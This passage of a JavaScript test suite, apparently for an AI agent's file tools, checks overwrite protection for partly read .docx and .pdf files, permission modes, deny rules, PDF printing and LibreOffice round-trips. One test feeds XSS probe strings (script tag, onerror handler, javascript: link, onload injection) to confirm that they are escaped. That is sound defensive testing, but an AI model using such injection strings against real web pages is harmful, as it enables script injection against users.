  check('7: … read to its end it is', /^Wrote .*\nReplaced the file that was there: 1[34],\d\d\d words\.$/.test(out), out.slice(-80));
  const seen = Zip.read(fs.readFileSync(path.join(FIXTURES, 'pandoc.docx')));
  if (seen.names().some((x) => /media/.test(x))) {
    fs.copyFileSync(path.join(FIXTURES, 'pandoc.docx'), at('picture.docx'));
    await read('picture.docx', { image: 1 });
    check('7: a look at a picture of it is no reading', /you have read only a part of its/.test(await write({ path: 'picture.docx', content: 'x' })), out);
  }

  // The permission rules see them as writes
  const D = (name, mode, target, more = {}) => decideApproval(name, `${target}\n(x)`, target, {}, { mode, cwd: tmp, rules: undefined, global: undefined, mcp: () => undefined, allowed: { mcp: () => false, reason: () => false, program: () => false }, ...more }).kind;
  check('7: Accept edits runs them in the project, Ask asks, Plan refuses, a protected path asks', documentTools.every(({ name }) => D(name, 'acceptEdits', at('a.docx')) === 'allow' && D(name, 'ask', at('a.docx')) === 'ask' && D(name, 'plan', at('a.docx')) === 'refuse' && D(name, 'acceptEdits', at('.git/a.docx')) === 'ask' && D(name, 'acceptEdits', '/elsewhere/a.docx') === 'ask'));
  check('7: an Edit rule is about them too', documentTools.every(({ name }) => ruleVerdict(compileRules({ deny: ['Edit(contracts/**)'] }), name, { path: 'contracts/a.docx' }, tmp)?.list === 'deny'));

  // ---- 8. A PDF ----
  out = await write({ path: 'report.pdf', content: REPORT });
  check('8: a run without the window says that there is no PDF, and what to do', /this run has no window\. Write a \.docx instead/.test(out), out);
  let page = null;
  services = { print: { pdf: async (html, opts) => ((page = { html, opts }), Buffer.from('%PDF-1.4 test')) } };
  out = await write({ path: 'report.pdf', content: REPORT });
  check('8: with it, the app prints a page that has no script and fetches nothing', out.startsWith(`Created ${at('report.pdf')} (PDF, `) && /default-src 'none'/.test(page.html) && page.html.includes('<img src="data:image/png;base64,') && page.html.includes('<h2>Numbers &amp; &quot;signs&quot; &lt;here&gt;</h2>') && page.html.includes('<h3 class="page">End</h3>') && page.html.includes('<th style="text-align:right">Units</th>'), page?.html);
  out = await write({ path: 'html.pdf', content: 'a <script>alert(1)</script> <img src=x onerror=alert(1)> [x](javascript:alert(1)) <https://e.example/"onload="x>' });
  check('8: HTML in the text is text', !/<script|<img|javascript:|"onload/.test(page.html.replace(/^[^]*<body>/, '')), page.html.replace(/^[^]*<body>/, ''));

  fs.writeFileSync(at('three.pdf'), pdf([['One'], ['Two'], ['Three']]));
  await read('three.pdf', { pages: '1-2' });
  out = await write({ path: 'three.pdf', content: 'x' });
  check('8: one of which two pages were read is not replaced', /you have read only the first 2 of its 3 pages\. Read the rest first, or write to another name\.$/.test(out) && !asked.length, out);
  await read('three.pdf', { pages: '3' });
  check('8: … once the third was, it is', /^Wrote /.test(await write({ path: 'three.pdf', content: 'x' })) && /^Replaces the file: .*KB\.$/.test(note()), asked);

  // ---- 9. Another program opens them ----
  if (spawnSync('soffice', ['--version']).status !== 0) console.log('     (no LibreOffice here: section 9 is left out)');
  else {
    const convert = (to, ...names) => execFileSync('soffice', [`-env:UserInstallation=file://${at('lo')}`, '--headless', '--convert-to', to, '--outdir', at('lo-out'), ...names.map(at)], { stdio: 'ignore', timeout: 120_000 });
    const opened = (name) => fs.readFileSync(at(`lo-out/${name}`), 'utf8');
    convert('txt:Text (encoded):UTF8', 'report.docx', 'letter.docx', 't-libreoffice.docx');
    check('9: LibreOffice opens the document, the filled template and the one with tracked changes', opened('report.txt').includes('Quarterly report') && opened('report.txt').includes('1. First') && opened('letter.txt').includes('Dear Dr. Müller & Co,') && opened('t-libreoffice.txt').includes('products'), opened('report.txt'));
    convert('csv', 'sales.xlsx', 'c-openpyxl.xlsx', 'invoice.xlsx');
    check('9: … and the workbooks, and works out their formulas', /South & ""East"""?,.*,42\.\d+%|900\.00,42\.8%/.test(opened('sales.csv')) && /North,.*,15,/.test(opened('c-openpyxl.csv')) && /Tax,240/.test(opened('invoice.csv')), [opened('sales.csv'), opened('c-openpyxl.csv'), opened('invoice.csv')]);
  }
  fs.rmSync(tmp, { recursive: true, force: true });
  done();
})();
